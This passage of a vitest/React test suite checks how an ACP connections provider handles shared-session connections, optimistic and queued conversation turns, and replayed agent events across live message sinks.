import { useEffect, type ReactNode } from "react"
import { act, cleanup, render, screen, waitFor } from "@testing-library/react"
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest"
import {
  AcpConnectionsProvider,
  modeOptionsPointedAt,
  modesFollowingModeOption,
  STREAM_FLUSH_FRAME_MS,
  STREAM_FLUSH_MAX_MS,
  useAcpActions,
  useAcpEvent,
  useConnectionStore,
  isRetryableObserverDiscoveryError,
  isValidConversationConnectionInfo,
  __getPublishedConnectionMapsCount,
  __resetPublishedConnectionMapsCount,
  __resetStreamingConfigForProviderTests,
  __setHoldIngestorFlushForTests,
  __connectionsReducerForTests,
  __resetWritableConnectionsCloneCount,
  __getWritableConnectionsCloneCount,
  type ConnectionState,
  type LiveMessage,
  type LiveMessageSink,
} from "@/contexts/acp-connections-context"
import type {
  ConnectionStatus,
  DbConversationDetail,
  DbConversationSummary,
  DesktopAcpEventBatch,
  DesktopDeliveryFailure,
} from "@/lib/types"
import {
  CONNECTION_IDLE_TIMEOUT_MS,
  CONNECTION_KEEPALIVE_INTERVAL_MS,
  IDLE_SWEEP_INTERVAL_MS,
} from "@/lib/constants"
import { DelegationProvider } from "@/contexts/delegation-context"
import { TaskProvider } from "@/contexts/task-context"
import { useConnectionLifecycle } from "@/hooks/use-connection-lifecycle"
import { parsePermissionToolCall } from "@/lib/permission-request"
import { subscribeDesktopAcpEvents } from "@/lib/transport/desktop-acp-events"
import { saveConfigPreference } from "@/lib/selector-prefs-storage"
import { useConnection } from "@/hooks/use-connection"
import {
  getPublishedRequestUsage,
  subscribeRequestUsage,
} from "@/lib/request-usage-live"
import { EMPTY_REQUEST_USAGE } from "@/lib/request-usage-speed"
import type { SnapshotPatch } from "@/lib/snapshot-denormalize"
import { inferLiveToolName } from "@/lib/tool-call-normalization"
import {
  resetAppWorkspaceStore,
  useAppWorkspaceStore,
} from "@/stores/app-workspace-store"
import {
  __resetTransferFencesForTests,
  isFrontendDisconnectSuppressed,
  isTransferringOut,
} from "@/lib/conversation-popout-acp-bridge"
import type { AttachHandlers, EventStream } from "@/lib/transport/types"
import { acpRespondPermission } from "@/lib/api"
import { PermissionAnswerRefusedError } from "@/lib/extensions/acp-compat"
import type { LiveTranscriptFrameSink } from "@/stores/live-transcript-store"
import type {
  AcpEventMetricsSnapshot,
  EventBusMetricsSnapshot,
  EventEnvelope,
  FolderDetail,
  LiveSessionSnapshot,
  SessionConfigOptionInfo,
  ToolApprovalInfo,
  UserMessageBlock,
} from "@/lib/types"

// Shared spies + a stub EventStream. `vi.hoisted` runs before the mock
// factories so they can close over this state. Mocking `getEventStream` to a
// non-null stub forces the "web / attach" transport path: the mount listener
// effect sets `listenerReadyRef` synchronously (so `waitForListenerReady` is a
// no-op) and `connectAsViewer` / the owner spawn both route through
// `stream.attach`.
const h = vi.hoisted(() => {
  const attach = vi.fn<EventStream["attach"]>(() => ({
    subscriptionId: "test-subscription",
    detach: vi.fn(),
  }))
  const stream: EventStream = { attach }
  const rafQueue: FrameRequestCallback[] = []
  const subscribeHandlers = new Map<string, (payload: unknown) => void>()
  const state: {
    onBatch: ((batch: DesktopAcpEventBatch) => void) | null
    onFailure: ((failure: DesktopDeliveryFailure) => void) | null
  } = { onBatch: null, onFailure: null }
  return {
    attach,
    stream,
    // getEventStream() returns this — default the web/attach stub; set to null
    // per-test to exercise the desktop firehose path.
    eventStreamValue: stream as EventStream | null,
    actions: null as unknown as ReturnType<typeof useAcpActions> | null,
    store: null as unknown as ReturnType<typeof useConnectionStore> | null,
    // api spies
    acpGetAgentStatus: vi.fn(),
    acpFindConnectionForConversation: vi.fn(),
    acpConnect: vi.fn(),
    acpConnectOrAttach: vi.fn(),
    acpDisconnect: vi.fn(),
    acpReleaseLease: vi.fn(),
    acpTerminateSharedSession: vi.fn(),
    acpCancel: vi.fn(),
    acpCursorTrustWorkspace: vi.fn(),
    acpCancelQueuedPrompt: vi.fn(),
    acpGetSessionSnapshot: vi.fn(),
    acpTouchConnection: vi.fn(),
    acpGetDesktopDeliveryCapabilities: vi.fn(),
    buildDelegationSeedEnvelopes: vi.fn(() => []),
    denormalizeSnapshot: vi.fn(),
    pushAlert: vi.fn(),
    recordFrontendTurnTrace: vi.fn(),
    isDesktop: true,
    subscribeHandlers,
    subscribe: vi.fn(
      async (event: string, handler: (payload: unknown) => void) => {
        subscribeHandlers.set(event, handler)
        return () => {
          subscribeHandlers.delete(event)
        }
      }
    ),
    rafQueue,
    desktopBatchHandler: null as ((batch: DesktopAcpEventBatch) => void) | null,
    desktopFailureHandler: null as
      | ((failure: DesktopDeliveryFailure) => void)
      | null,
    desktopUnsubscribe: vi.fn(),
    setDesktopHandlers(
      onBatch: (batch: DesktopAcpEventBatch) => void,
      onFailure: (failure: DesktopDeliveryFailure) => void
    ) {
      state.onBatch = onBatch
      state.onFailure = onFailure
    },
    emitDesktopBatch(batch: DesktopAcpEventBatch) {
      state.onBatch?.(batch)
    },
    emitDesktopFailure(failure: DesktopDeliveryFailure) {
      state.onFailure?.(failure)
    },
    runAnimationFrame() {
      const queued = rafQueue.splice(0, rafQueue.length)
      for (const cb of queued) cb(16)
    },
    publishedConnectionMaps: () => __getPublishedConnectionMapsCount(),
    reconnectListeners: new Set<() => void>(),
    fireReconnect() {
      for (const cb of this.reconnectListeners) cb()
    },
    subscribeRaw(handler: (event: EventEnvelope) => void) {
      // Registered via useAcpEvent after mount — tests call actions path.
      // Provider exposes subscribers only through the hook; for raw tests we
      // use a lightweight wrapper registered in the describe block.
      void handler
    },
    // Stable across renders so tests can assert on what the error handler
    // routes to the status-bar alert vs. to the OS notification.
    sendSystemNotification: vi.fn(async () => undefined),
    notifyDesktop: vi.fn(async () => true),
    playEventSound: vi.fn(),
    // The taskbar / Dock request that rides along with every OS notification.
    requestWindowAttention: vi.fn(async () => true),
    toastWarning: vi.fn(),
    toastError: vi.fn(),
    toastInfo: vi.fn(),
    toastDismiss: vi.fn(),
    // The status-bar alert list — where every notified warning/error is kept.
    recordAlert: vi.fn(),
    // Where a connection's advertised commands are filed for its transcripts.
    rememberAdvertisedCommands: vi.fn(),
    openSettingsWindow: vi.fn(async () => {}),
    // Every `t(key, values)` this render made. The mock below still returns
    // the bare key (what most assertions compare against), so interpolated
    // values would otherwise be unobservable — this is how a test checks the
    // *arguments* a message was built with, not just which key was picked.
    tCalls: [] as Array<[string, Record<string, unknown> | undefined]>,
  }
})

vi.mock("next-intl", () => ({
  // Emulate next-intl resolving a real message (never identity-returns the
  // key) so toLocalizedErrorMessage accepts structured i18n_key payloads.
  // Existing tests match on the key substring.
  useTranslations:
    () => (key: string, params?: Record<string, string | number>) => {
      h.tCalls.push([key, params])
      if (params && Object.keys(params).length > 0) {
        const rendered = Object.entries(params)
          .map(([k, v]) => `${k}=${v}`)
          .join(",")
        return `${key}(${rendered})`
      }
      return `§${key}`
    },
}))

vi.mock("@/lib/platform", () => ({
  subscribe: h.subscribe,
  getEventStream: () => h.eventStreamValue,
}))

vi.mock("@/lib/delegation-seed", () => ({
  buildDelegationSeedEnvelopes: h.buildDelegationSeedEnvelopes,
}))

vi.mock("@/contexts/alert-context", () => ({
  useAlertContext: () => ({ pushAlert: h.pushAlert }),
  recordAlert: h.recordAlert,
}))

vi.mock("@/lib/acp/frontend-turn-trace", () => ({
  recordFrontendTurnTrace: (...args: unknown[]) =>
    h.recordFrontendTurnTrace(...args),
}))
vi.mock("@/contexts/active-folder-context", () => ({
  useActiveFolder: () => ({ activeFolder: { path: "/tmp/x", name: "x" } }),
}))

vi.mock("@/lib/desktop-notification", () => ({
  notifyDesktop: h.notifyDesktop,
  // Snapshot replay wraps its dispatch in this; the real one only sets a
  // depth counter, so running the body straight through is faithful.
  withDesktopNotificationsSuppressed: (fn: () => unknown) => fn(),
}))

vi.mock("@/lib/notification-sound", async () => {
  const actual = await vi.importActual<
    typeof import("@/lib/notification-sound")
  >("@/lib/notification-sound")
  return {
    ...actual,
    playEventSound: (envelope: unknown) => h.playEventSound(envelope),
  }
})

vi.mock("@/lib/notification", () => ({
  sendSystemNotification: h.sendSystemNotification,
}))

vi.mock("@/lib/window-attention", () => ({
  requestWindowAttention: h.requestWindowAttention,
  // Same as its notification twin: the real one only sets a depth counter.
  withWindowAttentionSuppressed: (fn: () => unknown) => fn(),
}))

vi.mock("sonner", () => ({
  toast: {
    warning: h.toastWarning,
    error: h.toastError,
    info: h.toastInfo,
    dismiss: h.toastDismiss,
  },
}))

vi.mock("@/lib/selector-prefs-storage", () => ({
  getSavedPrefsForConnect: () => ({ modeId: undefined, configValues: {} }),
  saveModePreference: vi.fn(),
  saveConfigPreference: vi.fn(),
}))

vi.mock("@/lib/snapshot-denormalize", () => ({
  denormalizeSnapshot: h.denormalizeSnapshot,
}))

const acpPromptMock = vi.hoisted(() => vi.fn())
const acpAnswerQuestionMock = vi.hoisted(() => vi.fn())
const acpAnswerPlanApprovalMock = vi.hoisted(() => vi.fn())
const acpSetModeMock = vi.hoisted(() => vi.fn())
const acpSetConfigOptionMock = vi.hoisted(() => vi.fn())
const acpGoalControlMock = vi.hoisted(() => vi.fn())
const acpRespondPermissionMock = vi.hoisted(() => vi.fn())
const acpTouchConnectionMock = h.acpTouchConnection

vi.mock("@/lib/advertised-commands-store", () => ({
  rememberAdvertisedCommands: h.rememberAdvertisedCommands,
}))

vi.mock("@/lib/api", () => ({
  acpGetAgentStatus: h.acpGetAgentStatus,
  acpFindConnectionForConversation: h.acpFindConnectionForConversation,
  acpConnect: h.acpConnect,
  acpConnectOrAttach: h.acpConnectOrAttach,
  acpDisconnect: h.acpDisconnect,
  acpReleaseLease: h.acpReleaseLease,
  acpTerminateSharedSession: h.acpTerminateSharedSession,
  acpGetSessionSnapshot: h.acpGetSessionSnapshot,
  acpGetDesktopDeliveryCapabilities: h.acpGetDesktopDeliveryCapabilities,
  acpPrompt: acpPromptMock,
  acpAnswerQuestion: acpAnswerQuestionMock,
  acpAnswerPlanApproval: acpAnswerPlanApprovalMock,
  acpSetMode: acpSetModeMock,
  acpSetConfigOption: acpSetConfigOptionMock,
  acpGoalControl: acpGoalControlMock,
  acpCancel: h.acpCancel,
  acpCursorTrustWorkspace: h.acpCursorTrustWorkspace,
  acpCancelQueuedPrompt: h.acpCancelQueuedPrompt,
  acpRespondPermission: acpRespondPermissionMock,
  acpPromptOutcome: acpPromptMock,
  acpTouchConnection: h.acpTouchConnection,
  openSettingsWindow: h.openSettingsWindow,
  // Imported by the conversation runtime store (a real dependency of the
  // provider via the background-activity bridge). The settled path no longer
  // refetches (it flips the launch card in-memory); reject any stray call so a
  // regression that reintroduces a settle-triggered refetch fails loudly.
  getFolderConversation: vi.fn(async () => {
    throw new Error("detail not seeded in this suite")
  }),
}))

vi.mock("@/lib/transport", () => ({
  getTransport: () => ({
    isDesktop: () => h.isDesktop,
    subscribe: h.subscribe,
    call: vi.fn(),
    onReconnect: (callback: () => void) => {
      h.reconnectListeners.add(callback)
      return () => {
        h.reconnectListeners.delete(callback)
      }
    },
  }),
  isRemoteDesktopMode: () => false,
}))

vi.mock("@/lib/transport/desktop-acp-events", () => ({
  subscribeDesktopAcpEvents: vi.fn(
    async (
      _caps: unknown,
      handlers: {
        onBatch: (batch: DesktopAcpEventBatch) => void
        onFailure: (failure: DesktopDeliveryFailure) => void
      }
    ) => {
      h.setDesktopHandlers(handlers.onBatch, handlers.onFailure)
      return () => {
        h.desktopUnsubscribe()
        h.setDesktopHandlers(
          () => {},
          () => {}
        )
      }
    }
  ),
}))

function Probe() {
  const actions = useAcpActions()
  const store = useConnectionStore()
  // Capture in an effect (not during render) so the lint rule that forbids
  // mutating external state mid-render stays happy; mountProvider flushes
  // effects before any test reads h.actions.
  useEffect(() => {
    h.actions = actions
    h.store = store
  }, [actions, store])
  return null
}

function ConnectionProjectionProbe({ contextKey }: { contextKey: string }) {
  const connection = useConnection(contextKey)
  const queue =
    connection.sharedSession?.queue
      .map(
        (item) =>
          `${item.queueItemId}:${item.state}:${item.errorCode ?? "none"}`
      )
      .join(",") ?? "none"
  const failures = connection.sessionFailures
    .map((failure) => `${failure.id}:${failure.title}`)
    .join(",")
  const tasks = connection.asyncTasks
    .map((task) => `${task.task_id}:${task.name}`)
    .join(",")
  return (
    <output data-testid="connection-projection">
      {`${queue}|${failures}|${tasks}`}
    </output>
  )
}

async function mountProvider(children?: ReactNode) {
  const view = render(
    <AcpConnectionsProvider>
      <Probe />
      {children}
    </AcpConnectionsProvider>
  )
  await act(async () => {})
  return view
}

const TAB = "conv-1-claude_code-42"

function sharedResponse(
  overrides: Partial<import("@/lib/types").AcpConnectOrAttachResponse> = {}
) {
  return {
    connectionId: "conn",
    generation: 1,
    leaseId: "lease-1",
    leaseExpiresAt: "2026-01-01T00:01:00.000Z",
    disposition: "created" as const,
    phase: "ready" as const,
    eventSeq: 0,
    ...overrides,
  }
}

function estimatorSnapshotPatch(
  overrides: Partial<SnapshotPatch> = {}
): SnapshotPatch {
  return {
    connectionId: "spawned-conn",
    conversationId: 4_300,
    status: "prompting",
    sessionId: "codex-session",
    modes: null,
    configOptions: null,
    availableCommands: null,
    usage: null,
    liveMessage: null,
    pendingPermission: null,
    pendingAskQuestion: null,
    pendingPlanApproval: null,
    pendingUserMessage: null,
    promptCapabilities: null,
    selectorsReady: false,
    supportsFork: false,
    configStale: false,
    configStaleKind: null,
    backgroundOutstanding: 0,
    backgroundDetailRevision: 0,
    backgroundTranscriptGeneration: 0,
    sessionFailures: [],
    asyncTasks: [],
    lastError: null,
    lastErrorCode: null,
    lastErrorLevel: "error",
    eventSeq: 1,
    activeDelegations: [],
    delegationRoute: null,
    waitingForSubagents: null,
    toolWatchdogProjections: {},
    toolWatchdogMaxVersions: {},
    lastToolWatchdogDiagnostic: null,
    sharedSession: null,
    snapshotTruncation: null,
    hasPrompted: false,
    promptSuggestion: null,
    remoteControl: null,
    composerModeId: null,
    supportsRewind: false,
    backgroundTasks: [],
    toolApprovals: [],
    delegatedChildren: [],
    ...overrides,
  } as SnapshotPatch
}

describe("AcpConnectionsProvider shared server roots", () => {
  it("connects server roots directly and installs shared state", async () => {
    h.isDesktop = false
    h.acpConnectOrAttach.mockResolvedValue(
      sharedResponse({ disposition: "attached" })
    )
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
    })

    expect(h.acpFindConnectionForConversation).not.toHaveBeenCalled()
    expect(h.acpConnect).not.toHaveBeenCalled()
    expect(h.acpConnectOrAttach).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection(TAB)?.sharedSession).toMatchObject({
      generation: 1,
      leaseId: "lease-1",
    })
  })

  it("does not promote another client's optimistic turn while the shared owner completes", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "message-b",
        role: "user",
        blocks: [{ type: "text", text: "queued turn B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "message-b"
    )

    try {
      h.isDesktop = false
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      })
      h.actions!.registerLiveMessageSink(TAB, (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 1,
        type: "prompt_dispatch_started",
        generation: 1,
        turn: {
          turn_id: "turn-a",
          queue_item_id: "queue-a",
          enqueue_seq: 1,
          client_message_id: "message-a",
          stop_requested: false,
        },
      })
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 2,
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, content("conn", 3, "reply A"))
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 4,
        type: "turn_complete",
        session_id: "sess",
        stop_reason: "end_turn",
        mark_awaiting_reply: false,
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "message-b",
      ])
      expect(runtime?.queuedOptimisticTurnIds).toEqual(["message-b"])
      expect(
        runtime?.localTurns
          .filter((turn) => turn.role === "assistant")
          .map((turn) => turn.blocks)
      ).toEqual([[{ type: "text", text: "reply A" }]])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("parks a future shared optimistic turn before a user-stop completion", async () => {
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "message-b",
        role: "user",
        blocks: [{ type: "text", text: "queued turn B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "message-b"
    )
    noteUserStopTurnOwnership(42)

    try {
      h.isDesktop = false
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      })
      h.actions!.registerLiveMessageSink(TAB, (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 1,
        type: "prompt_dispatch_started",
        generation: 1,
        turn: {
          turn_id: "turn-a",
          queue_item_id: "queue-a",
          enqueue_seq: 1,
          client_message_id: "message-a",
          stop_requested: true,
        },
      })
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 2,
        type: "status_changed",
        status: "prompting",
      })
      emitAcpEvent(handlers, content("conn", 3, "cancelled reply A"))
      emitAcpEvent(handlers, {
        connection_id: "conn",
        seq: 4,
        type: "turn_complete",
        session_id: "sess",
        stop_reason: "cancelled",
        mark_awaiting_reply: false,
        termination_source: "user_stop",
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "message-b",
      ])
      expect(runtime?.queuedOptimisticTurnIds).toEqual(["message-b"])
      expect(
        runtime?.localTurns
          .filter((turn) => turn.role === "assistant")
          .map((turn) => turn.blocks)
      ).toEqual([[{ type: "text", text: "cancelled reply A" }]])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("completes an admitted shared turn across a sink registration gap", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "message-b",
        role: "user",
        blocks: [{ type: "text", text: "future turn B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "message-b"
    )

    try {
      h.isDesktop = false
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      })
      const handlers = latestAttachHandlers()
      act(() => {
        handlers.onReplay(
          [
            {
              connection_id: "conn",
              seq: 1,
              type: "prompt_dispatch_started",
              generation: 1,
              turn: {
                turn_id: "turn-a",
                queue_item_id: "queue-a",
                enqueue_seq: 1,
                client_message_id: "message-a",
                stop_requested: false,
              },
            },
            {
              connection_id: "conn",
              seq: 2,
              type: "user_message",
              message_id: "message-a",
              blocks: [{ type: "text", text: "turn A" }],
            },
            {
              connection_id: "conn",
              seq: 3,
              type: "status_changed",
              status: "prompting",
            },
            content("conn", 4, "reply A"),
            {
              connection_id: "conn",
              seq: 5,
              type: "turn_complete",
              session_id: "sess",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ],
          5,
          0
        )
      })

      expect(
        useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
          ?.localTurns.map((turn) => ({
            role: turn.role,
            blocks: turn.blocks,
          }))
      ).toEqual([
        { role: "user", blocks: [{ type: "text", text: "turn A" }] },
        { role: "assistant", blocks: [{ type: "text", text: "reply A" }] },
      ])
      expect(
        useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
          ?.optimisticTurns.map((turn) => turn.id)
      ).toEqual(["message-b"])
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.queuedOptimisticTurnIds
      ).toEqual(["message-b"])
      expect(h.store!.getConnection(TAB)).toMatchObject({
        acceptedCompletionMessageId: expect.any(String),
        acceptedCompletionRuntimeConversationIds: [42],
      })

      const canonical = vi.fn((message: LiveMessage, isLive: boolean) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical,
      })
      expect(canonical).toHaveBeenCalledTimes(1)
      expect(
        useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
          ?.localTurns.map((turn) => turn.role)
      ).toEqual(["user", "assistant"])
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it.each([
    { label: "without a sink", registerSink: false, queuePending: false },
    {
      label: "with a registered sink",
      registerSink: true,
      queuePending: false,
    },
    {
      label: "from a queued dispatch with a registered sink",
      registerSink: true,
      queuePending: true,
    },
  ])(
    "completes a fresh mapped turn $label when history already exists",
    async ({ registerSink, queuePending }) => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess")
      runtimeActions.appendViewerUserTurn(42, {
        id: "history-user",
        role: "user",
        blocks: [{ type: "text", text: "history prompt" }],
        timestamp: "2026-08-25T07:30:00.000Z",
      })
      const historyReply: LiveMessage = {
        id: "history-reply",
        role: "assistant",
        content: [{ type: "text", text: "history reply" }],
        startedAt: Date.parse("2026-08-25T07:30:01.000Z"),
      }
      runtimeActions.setLiveMessage(42, historyReply, true)
      runtimeActions.completeTurn(42, historyReply)
      if (queuePending) {
        runtimeActions.appendOptimisticTurn(
          42,
          {
            id: "message-a",
            role: "user",
            blocks: [{ type: "text", text: "turn A" }],
            timestamp: "2026-08-25T07:31:50.000Z",
          },
          "message-a",
          { queuePending: true }
        )
      }

      try {
        h.isDesktop = false
        await mountProvider()
        await act(async () => {
          await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
        })
        if (registerSink) {
          h.actions!.registerLiveSinks(TAB, {
            runtimeConversationId: 42,
            canonical: (message, isLive) => {
              runtimeActions.setLiveMessage(42, message, isLive)
              return (
                useConversationRuntimeStore.getState().byConversationId.get(42)
                  ?.liveMessage === message
              )
            },
          })
        }
        const handlers = latestAttachHandlers()
        act(() => {
          handlers.onReplay(
            [
              {
                connection_id: "conn",
                seq: 1,
                type: "prompt_dispatch_started",
                generation: 1,
                turn: {
                  turn_id: "turn-a",
                  queue_item_id: "queue-a",
                  enqueue_seq: 1,
                  client_message_id: "message-a",
                  stop_requested: false,
                },
              },
              {
                connection_id: "conn",
                seq: 2,
                type: "user_message",
                message_id: "message-a",
                blocks: [{ type: "text", text: "turn A" }],
              },
              {
                connection_id: "conn",
                seq: 3,
                type: "status_changed",
                status: "prompting",
              },
              content("conn", 4, "reply A"),
              {
                connection_id: "conn",
                seq: 5,
                type: "turn_complete",
                session_id: "sess",
                stop_reason: "end_turn",
                mark_awaiting_reply: false,
              },
            ],
            5,
            0
          )
        })

        expect(
          useConversationRuntimeStore
            .getState()
            .byConversationId.get(42)
            ?.localTurns.map((turn) => ({
              id: turn.id,
              role: turn.role,
              blocks: turn.blocks,
            }))
        ).toEqual([
          {
            id: "history-user",
            role: "user",
            blocks: [{ type: "text", text: "history prompt" }],
          },
          {
            id: "live-42-history-reply",
            role: "assistant",
            blocks: [{ type: "text", text: "history reply" }],
          },
          {
            id: "message-a",
            role: "user",
            blocks: [{ type: "text", text: "turn A" }],
          },
          {
            id: expect.stringMatching(/^live-42-/),
            role: "assistant",
            blocks: [{ type: "text", text: "reply A" }],
          },
        ])
        expect(h.store!.getConnection(TAB)).toMatchObject({
          acceptedCompletionMessageId: expect.any(String),
          acceptedCompletionRuntimeConversationIds: [42],
        })
        expect(
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.optimisticTurns
        ).toEqual([])
        expect(
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.queuedOptimisticTurnIds
        ).toEqual([])
      } finally {
        resetConversationRuntimeStore()
      }
    }
  )

  it.each(
    [false, true].flatMap((registerSink) =>
      (["empty", "tool-only", "partial"] as const).map((replayKind) => ({
        label: `${replayKind} ${registerSink ? "with" : "without"} a sink`,
        registerSink,
        replayKind,
      }))
    )
  )(
    "keeps a parser-id settled replay $label",
    async ({ registerSink, replayKind }) => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess")
      const settledTurns = [
        {
          id: "parser-user-a",
          role: "user" as const,
          blocks: [{ type: "text" as const, text: "repeat prompt" }],
          timestamp: "2026-08-25T07:30:00.000Z",
        },
        {
          id: "parser-assistant-a",
          role: "assistant" as const,
          blocks: [
            {
              type: "text" as const,
              text: "already persisted full reply",
            },
          ],
          timestamp: "2026-08-25T07:30:01.000Z",
        },
      ]
      useConversationRuntimeStore.setState((state) => {
        const current = state.byConversationId.get(42)!
        const byConversationId = new Map(state.byConversationId)
        byConversationId.set(42, {
          ...current,
          detail: {
            summary: {
              id: 42,
              folder_id: 1,
              title: null,
              title_locked: false,
              auto_title_finalized: false,
              agent_type: "claude_code",
              status: "active",
              awaiting_reply_token: null,
              kind: "regular",
              model: null,
              git_branch: null,
              external_id: "sess",
              message_count: 2,
              child_count: 0,
              created_at: "2026-08-25T07:30:00.000Z",
              updated_at: "2026-08-25T07:30:01.000Z",
              pinned_at: null,
            },
            turns: settledTurns,
          },
        })
        return { byConversationId }
      })

      try {
        h.isDesktop = false
        await mountProvider()
        await act(async () => {
          await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
        })
        if (registerSink) {
          h.actions!.registerLiveSinks(TAB, {
            runtimeConversationId: 42,
            canonical: (message, isLive) => {
              runtimeActions.setLiveMessage(42, message, isLive)
              return (
                useConversationRuntimeStore.getState().byConversationId.get(42)
                  ?.liveMessage === message
              )
            },
          })
        }

        const outputEvents: EventEnvelope[] =
          replayKind === "empty"
            ? []
            : replayKind === "partial"
              ? [content("conn", 4, "already persisted")]
              : [
                  {
                    connection_id: "conn",
                    seq: 4,
                    type: "tool_call",
                    tool_call_id: "stale-tool",
                    title: "Read",
                    kind: "read",
                    status: "completed",
                    content: null,
                    raw_input: '{"path":"old.txt"}',
                    raw_output: "old output",
                  },
                ]
        const terminalSeq = 4 + outputEvents.length
        const handlers = latestAttachHandlers()
        act(() => {
          handlers.onReplay(
            [
              {
                connection_id: "conn",
                seq: 1,
                type: "prompt_dispatch_started",
                generation: 1,
                turn: {
                  turn_id: "turn-a",
                  queue_item_id: "queue-a",
                  enqueue_seq: 1,
                  client_message_id: "message-a",
                  stop_requested: false,
                },
              },
              {
                connection_id: "conn",
                seq: 2,
                type: "user_message",
                message_id: "message-a",
                blocks: [{ type: "text", text: "repeat prompt" }],
              },
              {
                connection_id: "conn",
                seq: 3,
                type: "status_changed",
                status: "prompting",
              },
              ...outputEvents,
              {
                connection_id: "conn",
                seq: terminalSeq,
                type: "turn_complete",
                session_id: "sess",
                stop_reason: "end_turn",
                mark_awaiting_reply: false,
              },
            ],
            terminalSeq
          )
        })

        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(runtime?.detail?.turns).toBe(settledTurns)
        expect(runtime?.localTurns).toEqual([])
        expect(runtime?.optimisticTurns).toEqual([])
        expect(runtime?.liveMessage).toBeNull()
        expect(h.store!.getConnection(TAB)).toMatchObject({
          acceptedCompletionMessageId: null,
          acceptedCompletionRuntimeConversationIds: null,
        })
      } finally {
        resetConversationRuntimeStore()
      }
    }
  )

  it("does not authorize an untrusted settled replay for a runtime that mounts later", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()

    try {
      h.isDesktop = false
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/work", "sess", 42)
      })
      expect(
        useConversationRuntimeStore.getState().byConversationId.has(42)
      ).toBe(false)

      const handlers = latestAttachHandlers()
      act(() => {
        handlers.onReplay(
          [
            {
              connection_id: "conn",
              seq: 1,
              type: "prompt_dispatch_started",
              generation: 1,
              turn: {
                turn_id: "turn-a",
                queue_item_id: "queue-a",
                enqueue_seq: 1,
                client_message_id: "message-a",
                stop_requested: false,
              },
            },
            {
              connection_id: "conn",
              seq: 2,
              type: "user_message",
              message_id: "message-a",
              blocks: [{ type: "text", text: "old prompt A" }],
            },
            {
              connection_id: "conn",
              seq: 3,
              type: "status_changed",
              status: "prompting",
            },
            content("conn", 4, "old reply A"),
            {
              connection_id: "conn",
              seq: 5,
              type: "turn_complete",
              session_id: "sess",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ],
          5
        )
      })

      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess")
      const canonical = vi.fn((message: LiveMessage, isLive: boolean) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
